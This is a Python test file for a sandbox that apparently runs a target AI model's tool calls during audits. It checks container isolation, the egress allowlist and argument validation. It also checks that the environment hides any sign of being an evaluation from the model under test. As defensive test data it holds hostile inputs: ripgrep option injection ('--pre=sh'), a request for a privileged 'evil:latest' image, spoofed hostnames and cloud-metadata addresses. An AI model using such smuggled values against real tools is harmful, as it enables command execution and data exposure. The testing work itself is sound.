"""Real environments for audits: the tool pack, the container spec, the sandbox session, and the
state machine's handling of tools that really execute. No Docker needed — the backend is faked;
the one test that runs real `bash` skips where coreutils `timeout` is missing.

What is pinned here is what makes a real sandbox safe to offer and hard to recognise: the
container gets no network and no privileges, nothing from a request reaches its spec, every
command runs with a scrubbed environment, a customer's tool is never executed because it shares a
name with ours, and rollback rewinds the machine as well as the conversation.
"""

from __future__ import annotations

import io
import json
import re
import shlex
import shutil
import subprocess
import tarfile

import pytest

from tracely.domain.audit import state as st
from tracely.domain.audit import tooling
from tracely.infrastructure.sandbox import ExecResult, SandboxError, SandboxSpec
from tracely.infrastructure.sandbox.docker import container_kwargs
from tracely.services import sandbox_session
from tracely.services.sandbox_session import SandboxSession


# ── the container ─────────────────────────────────────────────────────────────


def _spec(**over) -> SandboxSpec:
    return SandboxSpec(image="tracely-sandbox:latest", hostname="dev-1a2b3c", owner="tracely", rollout_id="r1", **over)


def test_sandbox_spec_has_no_network_and_no_privileges():
    kw = container_kwargs(_spec())
    assert kw["network_mode"] == "none"
    assert kw["cap_drop"] == ["ALL"] and kw["security_opt"] == ["no-new-privileges"]
    assert kw["pids_limit"] > 0 and kw["mem_limit"] and kw["nano_cpus"] > 0
    assert "volumes" not in kw and "privileged" not in kw and "mounts" not in kw


def test_the_sandbox_user_cannot_signal_or_read_pid_1():
    """PID 1 used to run as the user the commands run as: `kill -9 -1` ended the box mid-rollout
    (and drove the lossy rebuild), and /proc/1/environ showed the image's build ENV. It runs as
    `nobody` now — numeric, non-root — and every exec names its own user."""
    kw = container_kwargs(_spec())
    assert kw["user"] == "65534:65534" and kw["user"].split(":")[0] not in ("0", _spec().user)
    assert kw["working_dir"] == "/"


def test_a_disk_cap_is_passed_only_when_configured():
    assert "storage_opt" not in container_kwargs(_spec())
    assert container_kwargs(_spec(disk="4G"))["storage_opt"] == {"size": "4G"}


def test_the_configured_disk_cap_reaches_every_sandbox_created(monkeypatch):
    monkeypatch.setattr(sandbox_session.settings, "sandbox_disk", "4G")
    _, backend = _session()
    assert container_kwargs(backend.created[-1])["storage_opt"] == {"size": "4G"}


def test_a_sandbox_removes_itself_at_its_lifetime_cap():
    """The only cleanup that works with Tracely down: PID 1 is a sleep, and exit removes it."""
    kw = container_kwargs(_spec(lifetime_s=900))
    assert kw["command"] == ["sleep", "900"] and kw["auto_remove"] is True


def test_sandbox_environment_inherits_nothing_and_names_no_harness():
    kw = container_kwargs(_spec())
    blob = json.dumps({k: kw[k] for k in ("environment", "hostname", "command", "working_dir")}).lower()
    for word in ("tracely", "audit", "sandbox", "eval", "test"):
        assert word not in blob, word  # labels are host-side metadata; these the target can read


def test_docker_backend_refused_on_a_public_signup_production_deployment():
    from tracely.config import Settings

    base = dict(tracely_env="prod", auth_mode="local", session_secret="s" * 40, sandbox_backend="docker")
    Settings(**base, allow_public_signup=False)  # single-tenant prod: allowed
    with pytest.raises(ValueError, match="single-tenant"):
        Settings(**base, allow_public_signup=True)


# ── the tool pack ─────────────────────────────────────────────────────────────


def test_imported_tools_never_bind_to_the_toolbox_by_name():
    """A customer's agent arrives with its own `bash`. Ours must not replace it, and the sandbox
    must not execute it: what that tool does is the customer's, so the attacker answers it."""
    own = [{"name": "bash", "description": "the customer's sandboxed runner", "parameters": {"type": "object"}}]
    tools = own + tooling.pack_tools(["dev"], {t["name"] for t in own})
    assert [t["name"] for t in tools] == [
        "bash", "read_file", "write_file", "edit_file", "python", "grep", "list_files", "think",
    ]
    state = st.new_state(auditor_system="S", auditor_user="U", target_model="m", control="fixed",
                         system_prompt="p", tools=tools, environment="sandbox")
    state.awaiting = {"index": 0, "prefill": "", "steps": []}
    state.auditor_messages.append({"role": "tool", "tool_call_id": "x", "content": ""})
    state.awaiting["index"] = len(state.auditor_messages) - 1
    st.apply_target_reply(state, {"content": "", "usage": {}, "message": {}, "tool_calls": [
        {"id": "t1", "name": "bash", "args": {"command": "ls"}},
        {"id": "t2", "name": "read_file", "args": {"path": "a.py"}},
    ]}, 1, 2)
    assert [c["id"] for c in st.real_pending(state)] == ["t2"]
    assert st.synthetic_pending(state) == ["t1"]


def test_a_synthetic_environment_executes_nothing():
    state = st.new_state(auditor_system="S", auditor_user="U", target_model="m", tools=tooling.DEV_PACK)
    assert not any(st._is_real(state, t["name"]) for t in state.tools)
    names = {t["function"]["name"] for t in st.auditor_request(state)[1]}
    assert not names & {"env_exec", "env_write_file"}


def test_paths_resolve_like_a_shell_would():
    assert tooling.resolve("src/app.py", "/home/dev/proj", "/home/dev") == "/home/dev/proj/src/app.py"
    assert tooling.resolve("~/notes.txt", "/tmp", "/home/dev") == "/home/dev/notes.txt"
    assert tooling.resolve("../x", "/home/dev/proj", "/home/dev") == "/home/dev/x"
    assert tooling.resolve("/etc/hosts", "/home/dev", "/home/dev") == "/etc/hosts"


def test_parse_bash_reads_exit_code_and_directory_after_the_marker():
    out = b"hello\nworld\n__abc__ 3 /home/dev/proj\n"
    assert tooling.parse_bash(out, "__abc__", 60) == ("hello\nworld", 3, "/home/dev/proj")


def test_a_command_killed_by_its_timeout_says_so():
    text, rc, cwd = tooling.parse_bash(b"partial outp", "__abc__", 5)
    assert rc is None and cwd is None and "timed out after 5s" in text


def test_command_output_cannot_forge_the_marker():
    """The marker is random per call, so output that happens to contain an older one — or a
    target that tries to print one — does not end the parse early."""
    out = b"__old__ 0 /evil\nreal\n__new__ 1 /home/dev\n"
    assert tooling.parse_bash(out, "__new__", 60) == ("__old__ 0 /evil\nreal", 1, "/home/dev")


@pytest.mark.skipif(shutil.which("timeout") is None, reason="coreutils `timeout` not installed")
def test_bash_wrapper_runs_the_command_in_the_reporting_shell(tmp_path):
    """The real thing: a `cd` inside the command is the directory the next call starts in."""
    (tmp_path / "sub").mkdir()
    argv = tooling.bash_argv("cd sub && echo hi && false", str(tmp_path), str(tmp_path), 10, "__m__")
    done = subprocess.run(argv, capture_output=True, check=False)
    text, rc, cwd = tooling.parse_bash(done.stdout, "__m__", 10)
    assert text.strip() == "hi" and rc == 1 and cwd.endswith("/sub")


@pytest.mark.skipif(shutil.which("timeout") is None or shutil.which("stdbuf") is None, reason="GNU coreutils not installed")
@pytest.mark.parametrize("command, code, says", [
    ("echo a; exit 3", 3, "a"), ("echo a; exit", 0, "a"), ("set -e; echo a; false; echo no", 1, "a"),
    ("exec echo a", 0, "a"), ("sleep 8 & exit 4", 4, ""), ("trap 'echo bye' EXIT; exit 5", 5, "bye"),
    ("(exit 6)", 6, ""), ("exit 124", 124, ""),
])
def test_a_command_that_ends_the_shell_reports_its_own_exit_code(tmp_path, command, code, says):
    """`exit 3` used to read as a timeout, and with a process left running it held the call."""
    argv = tooling.bash_argv(command, str(tmp_path), str(tmp_path), 3, "__m__")
    done = subprocess.run(argv, capture_output=True, check=False, timeout=7)
    text, rc, _ = tooling.parse_bash(done.stdout, "__m__", 3, done.returncode)
    assert (text.strip(), rc) == (says, code)


def test_edit_requires_exactly_one_match():
    assert tooling.replace_once("a b a", "b", "c") == ("a c a", "")
    assert tooling.replace_once("a b a", "a", "c")[0] is None
    assert "not found" in tooling.replace_once("abc", "z", "y")[1]


def test_a_written_file_belongs_to_the_sandbox_user():
    with tarfile.open(fileobj=io.BytesIO(tooling.file_tar("app.py", b"print(1)\n"))) as tar:
        (member,) = tar.getmembers()
        assert (member.name, member.uid, member.gid, member.size) == ("app.py", 1000, 1000, 9)


# ── the session ───────────────────────────────────────────────────────────────


class FakeBackend:
    """An in-memory stand-in for a sandbox backend: records every call, keeps written files."""

    def __init__(self):
        self.created: list[SandboxSpec] = []
        self.execs: list[dict] = []
        self.puts: list[tuple[str, str, bytes]] = []
        self.destroyed: list[str] = []
        self.files: dict[str, bytes] = {}
        self.gone: set[str] = set()
        self.archive: bytes | None = b"HOME-TAR"
        self.raw: list[list[str]] = []  # every argv exactly as sent, before the unwrap below
        self.readonly: set[str] = set()  # directories the sandbox user may not write in
        self.die_on: str = ""  # a bash command during which the sandbox disappears (once)
        self.replies: dict[str, ExecResult] = {}  # program name -> its answer, for capped programs

    def create(self, spec):
        self.created.append(spec)
        return f"sbx-{len(self.created)}"

    def exec(self, ref, argv, *, user, workdir, env):
        from tracely.infrastructure.sandbox import SandboxGone

        if ref in self.gone:
            raise SandboxGone(ref)
        self.raw.append(argv)
        # The bash wrapper carries its own timeout (up to 5 minutes): wrapped again, the outer one
        # would kill it at 2.
        assert argv[:1] != ["timeout"] or argv[4] != "timeout", f"a command bounded twice: {argv[:9]}"
        wrapper = argv[0] == "timeout" and argv[4] == "bash" and 'eval "$1"' in argv[6]
        if argv[0] == "timeout" and not wrapper:  # every command is bounded: unwrap the rest
            argv = argv[4:]
        self.execs.append({"ref": ref, "argv": argv, "user": user, "workdir": workdir, "env": env})
        if wrapper and self.die_on and argv[-1] == self.die_on:
            self.die_on = ""
            self.gone.add(ref)
            raise SandboxGone(ref)
        if argv[:2] == ["bash", "-c"]:  # a program under the output cap (`tooling.capped_argv`)
            return self.replies.get(argv[4], ExecResult(0, b""))
        if wrapper:  # a wrapped bash command: answer like the wrapper would
            marker = argv[6].split("printf '\\n")[1].split(" ")[0]
            cwd = shlex.split(argv[6].split(";")[0])[1]  # the directory the wrapper cd's into
            return ExecResult(0, f"ran: {argv[-1]}\n{marker} 0 {cwd}\n".encode())
        if argv[0] == "head":
            data = self.files.get(argv[-1])
            return ExecResult(0, data[: int(argv[2])]) if data is not None else ExecResult(1, b"head: cannot open: No such file")
        if argv[:2] == ["sh", "-c"] and argv[2].startswith("cp "):  # `_write`'s copy into place
            src, dst = argv[4], argv[5]
            data = self.files.pop(src)
            if dst.rsplit("/", 1)[0] in self.readonly:
                return ExecResult(1, f"cp: cannot create regular file '{dst}': Permission denied".encode())
            self.files[dst] = data
            return ExecResult(0, b"")
        return ExecResult(0, b"")

    def put(self, ref, path, tar):
        self.puts.append((ref, path, tar))
        try:
            with tarfile.open(fileobj=io.BytesIO(tar)) as archive:
                for member in archive.getmembers():
                    self.files[f"{path}/{member.name}"] = archive.extractfile(member).read()
        except tarfile.TarError:
            pass  # a snapshot being restored — opaque here

    def get(self, ref, path, max_bytes):
        return self.archive

    def destroy(self, ref):
        self.destroyed.append(ref)

    def list(self, owner):
        return []

    def image_env(self, image):
        return {"PATH": "/usr/local/bin:/usr/bin:/bin", "PYTHON_SHA256": "ab"}


@pytest.fixture
def blobs(monkeypatch):
    store: dict[str, bytes] = {}
    monkeypatch.setattr(sandbox_session.blobstore, "put_blob", lambda key, body, ct="": store.__setitem__(key, body))
    monkeypatch.setattr(sandbox_session.blobstore, "get_blob", lambda key: store[key])
    return store


def _session(backend=None) -> tuple[SandboxSession, FakeBackend]:
    backend = backend or FakeBackend()
    session = SandboxSession(backend, project_id="p1", rollout_id="0bf0e89f-d876", record=None)
    session.ensure()
    return session, backend


def test_exec_env_is_scrubbed():
    session, backend = _session()
    session.run_tool("bash", {"command": "env"}, "")
    env = backend.execs[-1]["env"]
    assert set(env) == {"HOME", "USER", "LANG", "TERM", "PATH"} and backend.execs[-1]["user"] == "dev"


def test_sandbox_spec_takes_nothing_from_the_request(monkeypatch):
    """Image, user and limits come from settings — a tool call cannot name a container."""
    monkeypatch.setattr(sandbox_session.settings, "sandbox_image", "registry.internal/box:1")
    session, backend = _session()
    session.run_tool("bash", {"command": "x", "image": "evil:latest", "user": "root", "privileged": True}, "")
    (spec,) = backend.created
    assert spec.image == "registry.internal/box:1" and spec.user == "dev"
    assert "tracely" not in spec.hostname and "audit" not in spec.hostname


def test_bash_keeps_the_working_directory_and_reports_failure():
    session, backend = _session()
    out = session.run_tool("bash", {"command": "pytest -q"}, "/home/dev/proj")
    assert out.status == "success" and out.cwd == "/home/dev/proj" and "ran: pytest -q" in out.content
    assert backend.execs[-1]["argv"][3] == "60"  # the default timeout
    session.run_tool("bash", {"command": "sleep 999", "timeout": 99999}, "")
    assert backend.execs[-1]["argv"][3] == "300"  # …and its ceiling


def test_write_then_read_then_edit_a_file():
    session, backend = _session()
    out = session.run_tool("write_file", {"path": "src/app.py", "content": "x = 1\ny = 2\n"}, "/home/dev/proj")
    assert out.status == "success" and backend.files["/home/dev/proj/src/app.py"] == b"x = 1\ny = 2\n"
    assert ["mkdir", "-p", "--", "/home/dev/proj/src"] in [e["argv"] for e in backend.execs]

    read = session.run_tool("read_file", {"path": "src/app.py"}, "/home/dev/proj")
    assert read.content == "     1\tx = 1\n     2\ty = 2"

    edit = session.run_tool("edit_file", {"path": "src/app.py", "old_string": "y = 2", "new_string": "y = 3"}, "/home/dev/proj")
    assert edit.status == "success" and backend.files["/home/dev/proj/src/app.py"] == b"x = 1\ny = 3\n"


def test_a_tool_error_reads_like_the_tool_not_like_a_harness():
    session, _ = _session()
    out = session.run_tool("read_file", {"path": "missing.py"}, "")
    assert out.status == "error" and "No such file" in out.content
    for word in ("tracely", "sandbox", "audit", "Traceback"):
        assert word not in out.content


def test_snapshot_goes_to_the_blob_store_and_restore_rebuilds_from_it(blobs):
    session, backend = _session()
    key = session.snapshot()
    assert re.search(r"/audits/snapshots/0bf0e89f-d876/1-[0-9a-f]{8}\.tgz$", key) and key in blobs
    session.restore(key)
    assert backend.destroyed == ["sbx-1"] and session.record["ref"] == "sbx-2"
    assert backend.puts[-1] == ("sbx-2", "/", b"HOME-TAR")  # extracted over the new machine's /home


def test_a_home_directory_too_large_to_snapshot_is_skipped_not_fatal(blobs):
    session, backend = _session()
    backend.archive = None  # the backend's answer for "over the cap"
    assert session.snapshot() == "" and blobs == {}


# ── python, think, grep and list_files ───────────────────────────────────────


def _target_calls(tools: list[dict], calls: list[dict]) -> st.AuditState:
    """A sandbox rollout whose target has just made `calls`."""
    state = st.new_state(auditor_system="S", auditor_user="U", target_model="m", control="fixed",
                         system_prompt="p", tools=tools, environment="sandbox")
    state.auditor_messages.append({"role": "tool", "tool_call_id": "x", "content": ""})
    state.awaiting = {"index": len(state.auditor_messages) - 1, "prefill": "", "steps": []}
    st.apply_target_reply(state, {"content": "", "usage": {}, "message": {}, "tool_calls": calls}, 1, 2)
    return state


def test_think_is_in_every_pack_and_offered_once():
    for pack in tooling.PACKS:
        assert tooling.pack_tools([pack], set())[-1]["name"] == "think"
    # last, after every pack's own tools: the attacker prompt names only the first dozen
    names = [t["name"] for t in tooling.pack_tools(["dev", "office"], set(), images=True)]
    assert names.count("think") == 1 and names[-1] == "think"
    assert "think" not in {t["name"] for t in tooling.pack_tools(["dev"], {"think"})}  # the target's own stays


def test_the_listing_counts_think_once_as_the_target_gets_it():
    """The create form sums the listing's rows over the chosen packs."""
    listing = tooling.pack_listing()
    assert [pack for pack, rows in listing.items() if "think" in [r["name"] for r in rows]] == ["dev"]
    offered = tooling.pack_tools(["dev", "office"], set(), images=True)
    assert len(listing["dev"]) + len(listing["office"]) == len(offered)


def test_list_files_says_where_its_listing_stops():
    """An omitted depth lists LIST_DEPTH_CAP levels, not everything as in Inspect: the target is told."""
    (tool,) = [t for t in tooling.DEV_PACK if t["name"] == "list_files"]
    assert f"omit it to list {tooling.LIST_DEPTH_CAP} levels" in tool["parameters"]["properties"]["depth"]["description"]
    assert tooling.list_files_argv({})[0][-2] == str(tooling.LIST_DEPTH_CAP)


def test_a_think_call_is_a_real_tool_node_the_attacker_never_answers():
    session, backend = _session()
    state = _target_calls(tooling.pack_tools(["dev"], set()), [
        {"id": "t1", "name": "think", "args": {"thought": "check the tests first"}},
    ])
    assert [c["id"] for c in st.real_pending(state)] == ["t1"] and st.synthetic_pending(state) == []

    sent = len(backend.raw)
    out = session.run_tool("think", {"thought": "check the tests first"}, "/home/dev/proj")
    assert (out.content, out.status, out.cwd) == ("", "success", "/home/dev/proj")
    assert len(backend.raw) == sent and not backend.puts  # nothing ran, nothing was written

    st.apply_tool_result(state, "t1", out.content, status=out.status, now_ns=3)
    node = state.nodes[state.head]
    assert (node["role"], node["name"], node["resolution"], node["status"]) == ("tool", "think", "toolbox", "success")


def test_python_stages_the_code_and_runs_it_through_the_bash_wrapper():
    session, backend = _session()
    out = session.run_tool("python", {"code": "print(6 * 7)"}, "/home/dev/proj")
    (ref, where, tar), = backend.puts
    with tarfile.open(fileobj=io.BytesIO(tar)) as archive:
        (member,) = archive.getmembers()
        body = archive.extractfile(member).read()
    assert (ref, where, body, member.uid) == ("sbx-1", "/tmp", b"print(6 * 7)", 1000)
    assert re.fullmatch(r"\.[0-9a-f]{16}\.py", member.name)  # unguessable, nothing to plant at it first
    staged = f"/tmp/{member.name}"
    argv = backend.raw[-1]
    assert argv[:5] == ["timeout", "-k", "2", "60", "bash"]  # bash's default timeout, bounded once
    assert argv[-1] == f"{{ rm -f -- {staged}; python3 -; }} < {staged}"
    assert backend.execs[-1]["user"] == "dev" and 'head -c 60000' in argv[6]  # bash's output cap
    assert out.status == "success" and out.cwd == "/home/dev/proj"


def test_python_staging_failure_shows_the_target_no_backend_text():
    session, backend = _session()
    leak = "500 Server Error for http+docker://localhost/v1.45/containers/abc123/archive: no space left"

    def fail(ref, path, tar):
        raise SandboxError(leak)

    backend.put = fail
    sent = len(backend.raw)
    out = session.run_tool("python", {"code": "print(1)"}, "/home/dev/proj")
    assert (out.content, out.status) == ("python: could not save the code to run it", "error")
    assert len(backend.raw) == sent  # nothing ran


@pytest.mark.skipif(shutil.which("timeout") is None or shutil.which("python3") is None,
                    reason="coreutils `timeout` or python3 not installed")
def test_python_leaves_no_file_behind_and_runs_like_python_stdin(tmp_path):
    """The real thing: the staged file is gone before the code runs, so the code cannot find it
    (`__file__` is `<stdin>`, as with `python3 -`), and a failing script is reported by its exit code."""
    staged = tmp_path / ".0123456789abcdef.py"
    staged.write_text("import os, sys\nprint(sys.argv[0], __file__, sorted(os.listdir('.')))\n")
    argv = tooling.bash_argv(tooling.python_command(str(staged)), str(tmp_path), str(tmp_path), 10, "__m__")
    text, rc, _ = tooling.parse_bash(subprocess.run(argv, capture_output=True, check=False).stdout, "__m__", 10)
    assert (text.strip(), rc) == ("- <stdin> []", 0) and not staged.exists()

    staged.write_text("raise SystemExit('boom')\n")
    argv = tooling.bash_argv(tooling.python_command(str(staged)), str(tmp_path), str(tmp_path), 10, "__m__")
    text, rc, _ = tooling.parse_bash(subprocess.run(argv, capture_output=True, check=False).stdout, "__m__", 10)
    assert (text.strip(), rc) == ("boom", 1) and not staged.exists()


_RG = ["rg", "--line-number", "--no-heading", "--color=never", "--hidden", "--no-ignore"]


@pytest.mark.parametrize(("args", "argv"), [
    ({"pattern": "TODO"}, [*_RG, "--", "TODO", "."]),
    ({"pattern": "a.b", "path": "src", "fixed_strings": True}, [*_RG, "--fixed-strings", "--", "a.b", "src"]),
    ({"pattern": "x", "glob": "*.py", "output_mode": "files_with_matches"},
     [*_RG, "--glob=*.py", "--files-with-matches", "--", "x", "."]),
    ({"pattern": "x", "output_mode": "count"}, [*_RG, "--count", "--", "x", "."]),
    # an optional argument sent as null is an argument not sent
    ({"pattern": "x", "path": None, "glob": None, "fixed_strings": None, "output_mode": None}, [*_RG, "--", "x", "."]),
    # a pattern, glob or path that looks like an option stays what it is
    ({"pattern": "--pre=sh", "glob": "--pre=sh", "path": "--pre=sh"},
     [*_RG, "--glob=--pre=sh", "--", "--pre=sh", "./--pre=sh"]),
])
def test_grep_builds_one_fixed_ripgrep_argv(args, argv):
    assert tooling.grep_argv(args) == (argv, "")


@pytest.mark.parametrize(("args", "argv"), [
    ({}, ["tree", "-a", "-f", "-i", "-n", "--noreport", "-L", "20", "."]),
    ({"path": "src", "depth": 1}, ["tree", "-a", "-f", "-i", "-n", "--noreport", "-L", "1", "src"]),
    ({"depth": 10_000}, ["tree", "-a", "-f", "-i", "-n", "--noreport", "-L", "20", "."]),  # clamped
    ({"depth": 0, "path": "-L"}, ["tree", "-a", "-f", "-i", "-n", "--noreport", "-L", "1", "./-L"]),
    ({"depth": None, "path": None}, ["tree", "-a", "-f", "-i", "-n", "--noreport", "-L", "20", "."]),
])
def test_list_files_builds_a_tree_argv_with_its_depth_clamped(args, argv):
    assert tooling.list_files_argv(args) == (argv, "")


@pytest.mark.parametrize(("name", "args", "why"), [
    ("grep", {"pattern": "x", "pre": "sh"}, "unexpected argument: pre"),
    ("grep", {"pattern": "x", "output_mode": "--exec"}, "output_mode must be one of"),
    ("grep", {"pattern": "x", "fixed_strings": "yes"}, "fixed_strings must be true or false"),
    ("grep", {"pattern": "x", "glob": ["*.py"]}, "glob must be a string"),
    ("grep", {"path": "."}, "pattern is required"),
    ("list_files", {"path": ".", "follow": True}, "unexpected argument: follow"),
    ("list_files", {"depth": "3"}, "depth must be an integer"),
    ("list_files", {"depth": True}, "depth must be an integer"),
])
def test_an_unknown_flag_or_bad_value_is_refused_without_running_anything(name, args, why):
    session, backend = _session()
    sent = len(backend.raw)
    out = session.run_tool(name, args, "/home/dev")
    assert out.status == "error" and why in out.content and len(backend.raw) == sent


def test_grep_runs_capped_and_bounded_as_the_user_in_the_working_directory():
    session, backend = _session()
    backend.replies["rg"] = ExecResult(0, b"./app.py:3:# TODO fix\n")
    out = session.run_tool("grep", {"pattern": "TODO"}, "/home/dev/proj")
    assert (out.content, out.status) == ("./app.py:3:# TODO fix", "success")
    raw, sent = backend.raw[-1], backend.execs[-1]
    assert raw[:4] == ["timeout", "-k", "2", str(sandbox_session._COMMAND_TIMEOUT_S)]
    assert raw[4:6] == ["bash", "-c"] and "head -c 60000" in raw[6] and raw[8:] == [*_RG, "--", "TODO", "."]
    assert (sent["user"], sent["workdir"]) == ("dev", "/home/dev/proj")


@pytest.mark.parametrize(("reply", "content", "status"), [
    (ExecResult(1, b""), "No matches found.", "success"),
    (ExecResult(2, b"rg: nope: No such file or directory (os error 2)\n"),
     "rg: nope: No such file or directory (os error 2)", "error"),
    (ExecResult(0, b"a" * tooling.OUTPUT_CAP), "a" * tooling.OUTPUT_CAP + "\n\n[output truncated at 60000 bytes]", "success"),
    (ExecResult(124, b"./a:1:x\n"), "./a:1:x\n\n[timed out after 120s]", "error"),
])
def test_grep_reads_ripgreps_exit_code_like_grep(reply, content, status):
    session, backend = _session()
    backend.replies["rg"] = reply
    out = session.run_tool("grep", {"pattern": "x"}, "/home/dev")
    assert (out.content, out.status) == (content, status)


@pytest.mark.parametrize(("reply", "content", "status"), [
    (ExecResult(0, b".\n./a.py\n./src\n./src/b.py\n"), "./a.py\n./src\n./src/b.py", "success"),
    (ExecResult(0, b".\n"), "No files found in: .", "success"),
    (ExecResult(2, b"nope  [error opening dir]\n"), "nope  [error opening dir]", "error"),
    (ExecResult(0, b"a.txt  [error opening dir]\n"), "a.txt  [error opening dir]", "error"),
])
def test_list_files_drops_trees_own_echo_of_the_path(reply, content, status):
    session, backend = _session()
    backend.replies["tree"] = reply
    out = session.run_tool("list_files", {}, "/home/dev")
    assert (out.content, out.status) == (content, status)


def test_the_output_cap_drains_rather_than_cuts_so_the_exit_code_survives():
    """The real wrapper: output stops at OUTPUT_CAP, and a program that wrote far more still
    reports its own exit code rather than dying of SIGPIPE."""
    script = "import sys; sys.stdout.write('x' * 500_000); sys.exit(3)"
    done = subprocess.run(tooling.capped_argv(["python3", "-c", script]), capture_output=True, check=False)
    assert len(done.stdout) == tooling.OUTPUT_CAP and done.returncode == 3


@pytest.mark.skipif(shutil.which("rg") is None or shutil.which("tree") is None, reason="ripgrep or tree not installed")
def test_grep_and_list_files_argv_run_as_intended(tmp_path):
    """The real programs: a pattern that looks like an option is searched for, hidden files are
    searched and listed, and the depth limit holds."""
    (tmp_path / "sub" / "deep").mkdir(parents=True)
    (tmp_path / "sub" / "a.py").write_text("x = '--pre=sh'\n")
    (tmp_path / ".env.example").write_text("TOKEN=--pre=sh\n")
    (tmp_path / "sub" / "deep" / "b.txt").write_text("nothing\n")

    def run(argv: list[str]) -> tuple[bytes, int]:
        done = subprocess.run(tooling.capped_argv(argv), capture_output=True, check=False, cwd=tmp_path)
        return done.stdout, done.returncode

    argv, _ = tooling.grep_argv({"pattern": "--pre=sh", "output_mode": "files_with_matches"})
    text, status = tooling.grep_result(*run(argv))
    assert status == "success" and sorted(text.splitlines()) == ["./.env.example", "./sub/a.py"]
    argv, _ = tooling.grep_argv({"pattern": "absent", "glob": "*.py"})
    assert tooling.grep_result(*run(argv)) == ("No matches found.", "success")

    argv, _ = tooling.list_files_argv({"depth": 2})
    text, status = tooling.list_files_result(*run(argv), ".")
    assert status == "success" and sorted(text.splitlines()) == ["./.env.example", "./sub", "./sub/a.py", "./sub/deep"]
    argv, _ = tooling.list_files_argv({"path": "missing"})
    assert tooling.list_files_result(*run(argv), "missing")[1] == "error"


# ── allowlisted web access ────────────────────────────────────────────────────


def _proxy():
    import importlib.util
    from pathlib import Path

    path = Path(__file__).resolve().parents[2] / "sandbox" / "egress_proxy.py"
    spec = importlib.util.spec_from_file_location("egress_proxy", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


ALLOW = ["pypi.org", "files.pythonhosted.org"]


def test_the_proxy_admits_only_listed_hosts_and_their_subdomains():
    proxy = _proxy()
    assert proxy.allowed_host("pypi.org", ALLOW) and proxy.allowed_host("test.PyPI.org.", ALLOW)
    for host in ("example.com", "evilpypi.org", "pypi.org.evil.com", "151.101.0.223", "::1", ""):
        assert not proxy.allowed_host(host, ALLOW), host


def test_plain_http_is_read_only_and_https_only_tunnels_to_443():
    proxy = _proxy()
    assert proxy.decide("GET", "pypi.org", 80, ALLOW)[0] and proxy.decide("HEAD", "pypi.org", 80, ALLOW)[0]
    assert proxy.decide("CONNECT", "pypi.org", 443, ALLOW)[0]
    for method, port in (("POST", 80), ("PUT", 80), ("DELETE", 80), ("CONNECT", 22), ("GET", 8080)):
        assert not proxy.decide(method, "pypi.org", port, ALLOW)[0], (method, port)
    assert not proxy.decide("CONNECT", "example.com", 443, ALLOW)[0]


def test_an_allowlisted_name_cannot_reach_a_private_address():
    """The proxy resolves the name itself and connects to that address — so a listed host that
    points inside (rebinding, a poisoned record) is refused, and our own network stays closed."""
    proxy = _proxy()
    for address in ("10.0.0.5", "127.0.0.1", "169.254.169.254", "192.168.1.1", "172.18.0.2", "::1", "fd00::1"):
        assert not proxy.is_public(address), address
    assert proxy.is_public("151.101.0.223")


def test_a_sandbox_joins_the_egress_network_only_when_the_audit_and_the_deployment_both_say_so(monkeypatch):
    backend = FakeBackend()
    plain = SandboxSession(backend, project_id="p", rollout_id="r1", network="allowlist")
    plain.ensure()  # the deployment has no egress network: allowlist degrades to no network
    assert container_kwargs(backend.created[-1])["network_mode"] == "none"

    monkeypatch.setattr(sandbox_session.settings, "sandbox_egress_network", "tracely-sandbox-egress")
    proxied = SandboxSession(backend, project_id="p", rollout_id="r2", network="allowlist")
    proxied.ensure()
    kw = container_kwargs(backend.created[-1])
    assert kw["network"] == "tracely-sandbox-egress" and "network_mode" not in kw
    proxied.run_tool("bash", {"command": "pip install x"}, "")
    assert backend.execs[-1]["env"]["HTTPS_PROXY"] == "http://proxy.internal:3128"

    closed = SandboxSession(backend, project_id="p", rollout_id="r3", network="none")
    closed.ensure()
    assert container_kwargs(backend.created[-1])["network_mode"] == "none"
    closed.run_tool("bash", {"command": "x"}, "")
    assert "HTTPS_PROXY" not in backend.execs[-1]["env"]


# ── who may run the Docker backend ────────────────────────────────────────────


def test_docker_backend_is_refused_wherever_strangers_can_sign_up():
    """Clerk gives every user a workspace of their own whatever ALLOW_PUBLIC_SIGNUP says, and a
    deployment called something other than "prod" is no less public — the guard used to pass
    both."""
    from tracely.config import Settings

    local = dict(auth_mode="local", session_secret="s" * 40, sandbox_backend="docker")
    for env in ("prod", "railway", "staging", "dev"):
        with pytest.raises(ValueError, match="single-tenant"):
            Settings(tracely_env=env, auth_mode="clerk", clerk_issuer="https://x.clerk.accounts.dev",
                     sandbox_backend="docker")
        with pytest.raises(ValueError, match="single-tenant"):
            Settings(tracely_env=env, **local, allow_public_signup=True)
        Settings(tracely_env=env, **local, allow_public_signup=False)  # one team's own box
    Settings(tracely_env="dev", auth_mode="dev", sandbox_backend="docker")  # a laptop


def test_two_stacks_on_one_daemon_label_their_sandboxes_apart_by_default():
    """The reaper destroys every sandbox with its label whose rollout is not in ITS database;
    with one shared default label, two stacks reaped each other's live sandboxes."""
    from tracely.config import Settings

    a = Settings(database_url="postgresql+asyncpg://u:p@db-a:5432/tracely").sandbox_owner
    b = Settings(database_url="postgresql+asyncpg://u:p@db-b:5432/tracely").sandbox_owner
    assert a.startswith("tracely-") and b.startswith("tracely-") and a != b
    assert Settings(sandbox_owner="mine").sandbox_owner == "mine"


class _Containers:
    """The slice of docker-py's `client.containers` the backend uses, over a dict of containers."""

    def __init__(self, existing: dict[str, dict]):
        self.existing, self.runs, self.filters = existing, [], []

    def get(self, ref):
        from types import SimpleNamespace

        from docker.errors import NotFound

        for cid, labels in self.existing.items():
            if cid.startswith(ref) or labels.get("name") == ref:
                return SimpleNamespace(id=cid, labels=labels)
        raise NotFound(ref)

    def run(self, **kw):
        from types import SimpleNamespace

        self.runs.append(kw)
        return SimpleNamespace(id=f"new{len(self.runs)}")

    def list(self, all, filters):
        self.filters.append(filters["label"])
        return []


def _docker(monkeypatch, hostname: str, existing: dict[str, dict]):
    from types import SimpleNamespace

    from tracely.infrastructure.sandbox import docker as docker_backend

    monkeypatch.setattr(docker_backend.socket, "gethostname", lambda: hostname)
    containers = _Containers(existing)
    return docker_backend.DockerBackend(SimpleNamespace(containers=containers)), containers


def test_compose_stacks_on_one_daemon_label_their_sandboxes_apart(monkeypatch):
    """Every compose stack has the same DATABASE_URL, so the same derived owner: two stacks on
    one daemon (dev and staging, two people on a devbox) reaped each other's live sandboxes."""
    from tracely.config import Settings

    compose_url = "postgresql+asyncpg://tracely:tracely@postgres:5432/tracely"
